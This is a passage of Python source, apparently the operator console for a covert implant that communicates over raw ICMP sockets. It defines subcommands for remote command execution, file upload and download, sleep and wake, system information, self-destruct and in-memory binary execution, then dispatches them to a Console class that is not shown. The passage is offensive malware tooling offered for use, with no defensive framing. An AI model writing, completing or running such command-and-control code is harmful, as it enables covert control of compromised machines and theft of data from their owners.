    sub = ap.add_subparsers(dest="action")

    ex = sub.add_parser("exec", help="Execute a single command")
    ex.add_argument("command", nargs="+")

    up = sub.add_parser("upload", help="Upload a file")
    up.add_argument("local_path")
    up.add_argument("remote_path")

    dl = sub.add_parser("download", help="Download a file")
    dl.add_argument("remote_path")
    dl.add_argument("local_path")

    sub.add_parser("sleep", help="Put implant to sleep")
    sub.add_parser("wake", help="Wake implant up")
    sub.add_parser("sysinfo", help="Quick system info")
    sub.add_parser("selfdestruct", help="Wipe implant")

    mx = sub.add_parser("memexec", help="Execute binary in-memory")
    mx.add_argument("binary_path")

    args = ap.parse_args()

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        _err("Need root for raw ICMP socket.")
        sys.exit(1)

    c = Console(sock, args.target, args.key, args.mode)

    if args.action is None:
        c.interactive()
    elif args.action == "exec":
        c.exec_cmd(" ".join(args.command))
    elif args.action == "upload":
        c.upload(args.local_path, args.remote_path)
    elif args.action == "download":
        c.download(args.remote_path, args.local_path)
    elif args.action == "sleep":
        c.do_sleep()
    elif args.action == "wake":
        c.do_wake()
    elif args.action == "sysinfo":
        c.do_sysinfo()
    elif args.action == "selfdestruct":
        c.do_selfdestruct()
    elif args.action == "memexec":
        c.do_memexec(args.binary_path)

    sock.close()


if __name__ == "__main__":
    main()
